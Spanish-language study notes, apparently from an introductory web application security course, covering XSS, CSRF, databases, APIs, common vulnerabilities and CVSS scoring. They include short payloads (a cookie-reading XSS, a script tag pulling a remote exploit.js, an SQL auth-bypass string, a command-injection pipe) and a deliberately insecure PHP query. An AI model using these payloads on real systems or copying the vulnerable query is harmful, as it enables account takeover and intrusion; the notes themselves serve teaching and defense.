Que hace?: Primero rompe el contexto HTML con `#">`, crea un tag `<img>` con `src=/` (inválido, siempre falla) y usa el handler **`onerror`** para ejecutar JavaScript cuando la imagen falla en cargar — en este caso, `alert(document.cookie)`. El browser procesa nuestro input como un DOM nuevo y ejecuta nuestro JS, mostrándonos el valor de la cookie en un popup.

#### El impacto real

Con esto, un atacante puede:
- **Robar cookies de sesión** y enviárselas a sí mismo → intentar usar ese valor para **autenticarse como la víctima** (por eso existe el atributo `HttpOnly` en `Set-Cookie`: hace que `document.cookie` no devuelva nada).
- Ejecutar **varios otros ataques** contra los usuarios de la app web.

El XSS es un tema inmenso que se cubre en profundidad en módulos posteriores — acá fue la introducción conceptual.

### Cross-Site Request Forgery (CSRF) (10/17)

El tercer tipo de vulnerabilidad front end causada por input sin filtrar es el **Cross-Site Request Forgery (CSRF)**. El CSRF puede aprovechar vulnerabilidades XSS para ejecutar ciertas queries y llamadas a la API sobre una aplicación web donde **la víctima está autenticada** → el atacante ejecuta acciones **como si fuera el usuario autenticado**. También puede usar otras técnicas (ej. HTTP parameters) para lograr lo mismo.

#### Ejemplo clásico: cambiar la contraseña de la víctima

Un ataque CSRF común para escalar privilegios es programar un payload en JavaScript que **cambia automáticamente la contraseña de la víctima** al valor que el atacante elija. Cuando la víctima ve el payload en la página vulnerable (ej. un comentario malicioso con el JS dentro), el código se ejecuta automáticamente usando la **sesión logueada de la víctima** para cambiar su password. Hecho eso, el atacante entra a la cuenta de la víctima y la controla.

#### CSRF contra admins

También se puede usar para atacar **admins**: estos suelen tener acceso a funciones sensibles que a veces permiten atacar y tomar control del back-end server (según la funcionalidad que la app les dé). En vez de un JS que robe la cookie, se carga un **archivo .js remoto**:

```html
"><script src=//www.example.com/exploit.js></script>
```

El `exploit.js` contendría el código malicioso que cambia la password. Desarrollarlo requiere **conocer el procedimiento de cambio de password y las APIs de esa app específica**: el atacante tiene que replicar la funcionalidad deseada y automatizarla (JS que cambie la password para esta web en particular).

#### Prevención

Aunque el back end debe detectar y filtrar input, siempre es importante **filtrar y sanitizar también en el front end** antes de que llegue al back end — y especialmente si el código se muestra directo en el cliente sin comunicarse con el server. Dos controles principales al aceptar input:

| Control | Descripción |
|---|---|
| **Sanitization** | Remover caracteres especiales y no-estándar del input antes de mostrarlo o guardarlo. |
| **Validation** | Asegurar que el input enviado coincida con el formato esperado (ej. que un email enviado tenga formato de email). |

Además, es importante **sanitizar la salida mostrada** (limpiar caracteres especiales o no estándar): así, si un atacante logra bypassear los filtros de front y back end, el output sanitizado evita el daño en el cliente. Con sanitización/validación de input y de output se previenen HTML injection y XSS.

Otras defensas:
- **WAF**: puede prevenir intentos de inyección automáticamente, **pero puede ser bypassado** → no reemplaza las buenas prácticas de código.
- **Protecciones anti-XSS integradas** en los browsers modernos (bloquean ejecución automática de JS).
- **Anti-CSRF**: la mayoría de las apps modernas piden un **token único por sesión/request**.
- **SameSite cookie attribute** (`SameSite=Strict` o `Lax`): restringe que el browser incluya cookies de autenticación en requests cross-origin.
- **Protecciones funcionales**: pedir la password actual antes de cambiarla, por ejemplo.

Punto importante : **todas estas defensas pueden ser bypassed en ciertos escenarios** es por eso XSS y CSRF siguen siendo riesgos significativos y no debemos subestimarlos por mas mecanismos modernos que haya. Deben tratarse como **capas adicionales, no como salvaguardas primarias**: la app debe ser segura **by design**, no inherentemente vulnerable y luego "protegida" por appliances. (El módulo enlaza el CSRF Prevention Cheat Sheet de OWASP para profundizar.)

### Back End Servers (11/17)

El **back end server** es el hardware y el sistema operativo del back end que hostea todas las aplicaciones necesarias para que la web app corra. Es el sistema real ejecutando todos los procesos y tareas que componen la aplicación web entera. En la arquitectura de 3 capas, encajaría en la **capa de acceso a datos** (Data access layer).

#### Software

El back end server contiene los otros 3 componentes del back end:
- **Web Server** (Apache, NGINX, IIS)
- **Database** (MySQL, MSSQL, Oracle)
- **Development Framework** (PHP, C#, Java)

Otros componentes de software que pueden vivir ahí: **hypervisors, contenedores (Docker) y WAFs**.

Existen muchas combinaciones populares de "stacks" para back end servers — conjuntos específicos de componentes. Los más comunes:

| Stack | Componentes |
|---|---|
| **LAMP** | Linux, Apache, MySQL y PHP |
| **WAMP** | Windows, Apache, MySQL y PHP |
| **WINS** | Windows, IIS, .NET y SQL Server |
| **MAMP** | macOS, Apache, MySQL y PHP |
| **XAMPP** | Cross-Platform, Apache, MySQL y PHP/PERL |

#### Hardware

El back end server contiene todo el hardware necesario. Su poder y capacidad de performance determinan qué tan estable y responsiva será la web app. Como vimos en la sección de Arquitectura, muchas arquitecturas especialmente las de aplicaciones enormes distribuyen la carga sobre **muchos** back end servers que trabajan en conjunto para realizar las mismas tareas y entregar la app al usuario final.

Las web apps no tienen que correr directamente sobre un solo back end server: pueden aprovechar **data centers y servicios de cloud hosting** que proveen hosts virtuales para la aplicación.

### Databases (13/17)

Las web apps usan bases de datos del back end para almacenar contenido e información: assets core (imágenes, archivos), contenido de la app (posts, updates) o datos de usuarios (usernames y passwords). Así la app puede guardar y recuperar datos rápido y servir contenido dinámico distinto para cada usuario. Hay muchos tipos de DB, cada uno para cierto uso; los devs buscan velocidad, tamaño, escalabilidad y costo.

#### Relacionales (SQL)

Las bases de datos **relacionales (SQL)** guardan los datos en **tablas, filas y columnas**. Cada tabla puede tener **keys únicas** que enlazan tablas entre sí y crean relaciones.

Ejemplo del módulo: tabla `users` con columnas `id, username, first_name, last_name` (el `id` es la key de la tabla); tabla `posts` con `id, user_id, date, content`. Vinculamos el `id` de `users` con el `user_id` de `posts` para traer los datos del autor de cada post sin repetir toda su info en cada post. Una tabla puede tener más de una key: el `id` de `posts` puede enlazar con otra tabla de comentarios, y así sucesivamente.

A la relación entre tablas dentro de una DB se le llama **Schema**. Con esto, recuperar todos los datos sobre cierto elemento de todas las tablas es rápido y fácil con una sola query → las relacionales son muy rápidas y confiables para datasets grandes con estructura clara.

Las relacionales más comunes:

| Tipo | Descripción |
|---|---|
| **MySQL** | La más usada en internet. Open-source y completamente gratis |
| **MSSQL** | Implementación de Microsoft. Muy usada con Windows Servers y IIS |
| **Oracle** | Muy confiable para grandes empresas, frecuentemente actualizada. Puede ser costosa incluso para grandes negocios |
| **PostgreSQL** | Otra relacional gratis y open-source. Diseñada para ser fácilmente extensible sin cambios mayores al diseño inicial |

Otras comunes: SQLite, MariaDB, Amazon Aurora y Azure SQL.

#### No relacionales (NoSQL)

Las **NoSQL** no usan tablas, filas, columnas, primary keys, relaciones ni schemas. Almacenan datos con **varios modelos de storage**, según el tipo de dato. Por la falta de estructura definida, son muy escalables y flexibles — la mejor opción para datasets poco definidos.

Los 4 modelos de storage comunes:

1. **Key-Value** — guarda datos en JSON o XML: un key para cada par, y todo su contenido como value. Se parece a un diccionario/map de Python o PHP (`{'key':'value'}`): la key suele ser string, el value puede ser string, diccionario u objeto.
2. **Document-Based** — guarda datos en objetos JSON complejos, cada uno con ciertos meta-datos.
3. **Wide-Column**
4. **Graph**

Las NoSQL más comunes:

| Tipo | Descripción |
|---|---|
| **MongoDB** | La más común. Gratis y open-source; usa el modelo Document-Based y guarda datos en objetos JSON |
| **ElasticSearch** | Gratis y open-source; optimizada para almacenar y analizar datasets enormes — buscar datos dentro es muy rápido y eficiente |
| **Apache Cassandra** | También gratis y open-source; muy escalable y optimizada para manejar valores defectuosos con gracia |

Otras comunes: Redis, Neo4j, CouchDB y Amazon DynamoDB.

#### Uso en aplicaciones web

La mayoría de los lenguajes y frameworks modernos facilitan integrar, guardar y recuperar datos de varios tipos de DB. Primero hay que instalarla y levantarla en el back end server; después la app la usa. Ejemplo del módulo en PHP + MySQL:

```php
$conn = new mysqli("localhost", "user", "pass");        // conexión al server
$sql = "CREATE DATABASE database1"; $conn-&gt;query($sql) // crear DB
$conn = new mysqli("localhost", "user", "pass", "database1"); // conectar a la DB
$query = "select * from table_1"; $result = $conn-&gt;query($query); // queries con sintaxis MySQL desde PHP
```

Las apps web suelen usar **user input** al recuperar datos. Ejemplo de búsqueda de usuarios:

```php
$searchInput = $_POST['findUser'];
$query = "select * from users where name like '%$searchInput%'";
$result = $conn-&gt;query($query);
```

Y devuelven el resultado al usuario con un loop. Este ejemplo básico muestra lo fácil que es usar bases de datos — **pero si no está codeado de forma segura, lleva a issues como SQL Injection**.

### Development Frameworks & APIs (14/17)

Ademas de los servidores web que hostean apps en varios lenguajes, existen muchos **frameworks de desarrollo web** que ayudan a crear los core files y la funcionalidad de la app. Que son los frameworks? podemos verlos como estructuras basicas o preconstruidas sobre las cuales podemos empezar a construir a nuestro gusto o segun nuestra necesidad podemos ejemplificarlo como una casa prefabricada, ya viene con una estructura base sin necesidad de nosotros construir la casa desde 0 solo montamos esa base y ya ahi empezamos a diseñar lo demas.

Con la complejidad actual, crear una app moderna y sofisticada desde cero es difícil  por eso la mayoría se desarrolla con frameworks. Como las apps comparten funcionalidades comunes (ej. registro de usuarios), los frameworks permiten implementarlas rápido y linkearlas al front end. Los más comunes:

- **Laravel (PHP)**: usado por startups y empresas chicas — potente y fácil de desarrollar.
- **Express (Node.JS)**: usado por PayPal, Yahoo, Uber, IBM y MySpace.
- **Django (Python)**: usado por Google, YouTube, Instagram, Mozilla y Pinterest.
- **Rails (Ruby)**: usado por GitHub, Hulu, Twitch, Airbnb — e incluso Twitter en el pasado.

(Dato: los sitios populares suelen usar **varios** frameworks y web servers, no solo uno.)

#### APIs

Un aspecto clave del desarrollo back end es el uso de **Web APIs** y parámetros HTTP para conectar front end y back end: enviar datos de un lado a otro y ejecutar funciones de la app. El front end usa APIs para pedirle al back end tareas específicas con input específico; el back end procesa, ejecuta y devuelve una response que el front end renderiza al usuario final.

#### Query Parameters

El método default de enviar argumentos a una página: parámetros **GET y POST**. El front end especifica valores para ciertos parámetros; el back end los procesa y responde. Ejemplo: `/search.php?item=apples` (GET por URL); en POST van en el body:

```http
POST /search.php HTTP/1.1
...SNIP...

item=apples
```

Los query parameters permiten que una sola página reciba varios tipos de input, cada uno procesado distinto. Para otros escenarios, las Web APIs son más rápidas y eficientes.

#### Web APIs

Una **API (Application Programming Interface)** es una interfaz dentro de una app que especifica cómo puede interactuar con otras aplicaciones. En web apps, es lo que permite **acceso remoto a funcionalidad de componentes del back end**. No son exclusivas de web (se usan en software en general); las Web APIs se acceden usualmente **sobre HTTP** y son manejadas/traducidas por los web servers.

Ejemplos: una app del clima con API para traer el clima actual de una ciudad (pedís la URL de la API con el nombre o id de la ciudad y devuelve JSON); la API de Twitter (traer los últimos tweets de una cuenta en XML o JSON, e incluso enviar un tweet si estás autenticado).

Para habilitarlas, los devs desarrollan la funcionalidad en el back end usando estándares de API como **SOAP o REST**.

#### SOAP

El estándar **SOAP (Simple Objects Access)** comparte datos vía **XML**: la request se hace en XML dentro de una HTTP request, y la response también vuelve en XML. El front end se diseña para parsear ese XML.

Ventajas: muy útil para transferir **datos estructurados** (un objeto clase entero) o incluso **datos binarios**, y para compartir **objetos stateful** (compartir/cambiar el estado actual de una página) — cada vez más común en apps web y móviles modernas.
Desventaja: puede ser difícil para principiantes y requiere requests largas y complicadas incluso para queries chicas (una búsqueda o filtro básico). Ahí brilla REST.

#### REST

El estándar **REST (Representational State Transfer)** comparte datos a través del **path de la URL** (ej. `search/users/1`) y usualmente devuelve el output en **JSON** (ej. el userid 1).

A diferencia de los Query Parameters, las REST APIs se enfocan en páginas que esperan **un solo tipo de input pasado directo por el path**, sin especificar nombre ni tipo. Sirve para queries de search, sort o filter. Por eso las REST APIs rompen la funcionalidad de la app en **APIs más chicas** que permiten acciones más avanzadas → app más **modular y escalable**.

Las responses suelen ser JSON (el front end se desarrolla para manejarlas y renderizarlas); otros formatos posibles: XML, x-www-form-urlencoded o datos crudos. Ejemplo de JSON response a `GET /category/posts/`: el objeto con los posts del módulo (id → {date, content}).

REST usa varios métodos HTTP para distintas acciones:

- **GET** → recuperar datos
- **POST** → crear datos (**no idempotente**: repetirlo crea duplicados)
- **PUT** → crear o reemplazar datos existentes (**idempotente**: repetirlo da el mismo resultado)
- **DELETE** → borrar datos

### Common Web Vulnerabilities (15/17)

Si pentesteamos una app desarrollada internamente, o no encontramos exploits públicos para una app pública, podemos identificar vulnerabilidades **manualmente**. También podemos toparnos con vulnerabilidades por **configuraciones mal echas** o **misconfigured**  incluso en apps públicas  porque estas no vienen del software sino de errores de configuración de los devs(error humano o de diseño). Estos son algunos de los tipos más comunes, parte del **OWASP Top 10**:

#### Broken Authentication / Access Control

Entre las más comunes y peligrosas.

- **Broken Authentication**: vulnerabilidades que permiten **bypassear funciones de autenticación**  loguearse sin credenciales validas o que un usuario normal se vuelva admin sin privilegios.
- **Broken Access Control**: vulnerabilidades que permiten acceder a **páginas y funciones a las que no deberíamos**  ej. llamese un usuario normal entrando al panel de administrador.

Ejemplo: *College Management System 1.2* tiene un Auth Bypass simple que permite loguear sin cuenta, poniendo en el campo email: `' or 0=0 #` y cualquier password.

#### Malicious File Upload

Otro vector de ataque muy común para tomar control de la app: **subir scripts maliciosos**. Si la app tiene una `caracteristica`o`feature` de upload y no valida bien los archivos, podemos subir un script malicioso (ej. PHP) que nos permite **ejecutar comandos en el servidor remoto**.

Aunque es una vulnerabilidad básica, muchos devs no son conscientes del riesgo y no validan los uploads. Y otros sí validan, pero esos checks se pueden bypassear → igual se sube el script.

Ejemplo: *WordPress Plugin Responsive Thumbnail Slider 1.0* permite subir archivos arbitrarios con **doble extensión** (ej. `shell.php.jpg`). Hay hasta módulo de **Metasploit** para explotarlo fácil.

#### Command Injection

Muchas apps web ejecutan **comandos locales del SO** para ciertos procesos (ej. instalar un plugin ejecutando un comando que lo descarga, usando el nombre que le pasamos o automatizacion con scripts de terminal). Si el input no está bien filtrado/sanitizado, podemos **inyectar otro comando** para que se ejecute junto al original (ej. como nombre del plugin) → ejecutamos comandos directamente en el back end server y tomamos control.

Es muy extendida: los devs no sanitizan bien o usan tests débiles, y los atacantes bypassean los checks.

Ejemplo: *WordPress Plugin Plainview Activity Monitor 20161228* permite inyectar comandos en el valor `ip`, agregando simplemente `| COMANDO...` después del valor.

#### SQL Injection (SQLi)

Muy común. Como el Command Injection, ocurre cuando la app ejecuta una **query SQL que incluye un valor tomado del input del usuario**. El ejemplo de la sección de databases:

```php
$query = "select * from users where name like '%$searchInput%'";
```

Si el input no está filtrado ni validado, podemos ejecutar otra query SQL junto a la original → tomar control de la base de datos y de su server host, es por eso que es necesario sanitizar las consultar si queremos evitar este tipo de vulnerabilidades.

Ejemplo: el mismo *College Management System 1.2* sufre de SQLi: ejecutamos una query que siempre devuelve true → autenticamos exitosamente → entramos a la app. La misma vulnerabilidad sirve para extraer datos de la DB o hasta ganar control del server.

### Public Vulnerabilities (16/17)

Las vulnerabilidades de componentes back end más críticas son las que se pueden atacar **externamente** y que permiten tomar control del back end server **sin acceso local** (pentesting externo). Suelen nacer de errores de código durante el desarrollo del back end → hay una variedad enorme: desde vulns básicas (fáciles de explotar) hasta sofisticadas (requieren conocimiento profundo de toda la app).

#### CVE públicos

Como muchas organizaciones despliegan apps publicas (bien sean open-source o propietarias), estas son testeadas por expertos de todo el mundo, ademas dia a dia se descubren muchas vulnerabilidades, la mayoría se parcha y se publica con un **CVE (Common Vulnerabilities and Exposures)** con su score.

Muchos pentesters también crean **proof of concept exploits** para probar si una vuln pública es explotable y los comparten para uso público como conceptos educativos y para que las organizaciones a lo largo del mundo puedan parchar estas(aunque aveces no lo hacen). Esto hace que **buscar exploits públicos sea el primer paso** para las web apps:

1. **Identificar la versión de la app** — se encuentra en muchos lugares (ej. el source code). Para apps open-source, revisamos el repositorio para ver dónde se muestra el número de versión (ej. página `version.php`) y luego chequeamos esa misma página en nuestro target para confirmar.
2. **Buscar exploits públicos** para esa versión: Google, **Exploit DB**, **Rapid7 DB**, **Vulnerability Lab**.
3. Interés usual: exploits con score **8-10** o que lleven a **Remote Code Execution**. Si no hay, considerar otros tipos.

Además, estas vulns **no son exclusivas de la app**: aplican también a **componentes externos** que la app use (ej. un **plugin** → buscar vulns de ese plugin también).

#### CVSS

El **Common Vulnerability Scoring System** es el estándar open-source de la industria para medir la **severidad** de las vulnerabilidades. Lo usan organizaciones y gobiernos para producir scores precisos y consistentes → ayuda a **priorizar recursos** y responder a amenazas.

Los scores se calculan con métricas **Base, Temporal y Environmental**: las Base producen un score de **0 a 10**, modificado luego por Temporal y Environmental. La **NVD (National Vulnerability Database)** provee scores para casi todas las vulns públicas conocidas — pero solo **Base scores** (las características inherentes de la vuln). Sistemas vigentes: **CVSS v2 y v3** (v3 agregó métricas a Base y Environmental).

Ratings:

| CVSS V2.0 | |
|---|---|
| Severity | Base Score Range |
| Low | 0.0–3.9 |
| Medium | 4.0–6.9 |
| High | 7.0–10.0 |

| CVSS V3.0 | |
|---|---|
| Severity | Base Score Range |
| None | 0.0 |
| Low | 0.1–3.9 |
| Medium | 4.0–6.9 |
| High | 7.0–8.9 |
| Critical | 9.0–10.0 |

La NVD no factoriza Temporal/Environmental porque las primeras cambian con el tiempo (eventos externos) y las segundas son custom según el impacto en cada organización. La NVD ofrece **calculadoras CVSS v2 y v3** para ajustar el score con el riesgo propio — son interactivas: cada métrica se puede ajustar y ver cómo afecta al score final.

#### Vulnerabilidades del Back-end Server

Como con las apps, también hay que buscar vulns de otros componentes back end: el back end server y el webserver.

- Las más críticas están en los **web servers**, porque son públicamente accesibles por TCP. Ejemplo clásico: **Shellshock**, que afectó a Apache servers de 2014 y antes  usaba HTTP requests para ganar control remoto del back end server.
- Las vulns del **back end server o la database** usualmente se aprovechan **después** de ganar acceso local (vía vulns externas o en pentesting interno): sirven para escalar privilegios en el server/back-end network o controlar otros servers de la misma red.
- Aunque no sean directamente explotables desde afuera, siguen siendo **críticas** y deben parchearse para proteger la app entera.

### Next Steps (17/17)

Este modulo nos presento las aplicaciones web donde aprendi mucho  pero de ninguna manera todo  de las bases de aplicaciones web. Ahora tengo un entendimiento fundamental de cómo se construye una web app, cómo funciona y qué peligros puede introducir en un entorno corporativo.

Lo importante ahora es seguir con un **enfoque hands-on** para profundizar y aplicar lo aprendido. El módulo recomienda repasar el material en combinación con **desarrollar una pequeña aplicación web**:

| Paso | To-Do |
|---|---|
| 1 | Levantar una VM con un web server |
| 2 | Crear una página HTML |
| 3 | Diseñarla con CSS |
| 4 | Agregar funciones simples con JavaScript |
| 5 | Programar una aplicación web simple |
| 6 | Conectar la app a la base de datos |
| 7 | Experimentar con APIs |
| 8 | Testear la app en busca de vulnerabilidades y security holes |
| 9 | Ajustar el código y las configuraciones para cerrar las vulnerabilidades |

Desarrollar una web app chica da un entendimiento mucho más profundo de la estructura y funcionalidad. Aprender a set up y manejar un web server, el rol de la base de datos, y cómo se enlazan las piezas de código es una experiencia invaluable.

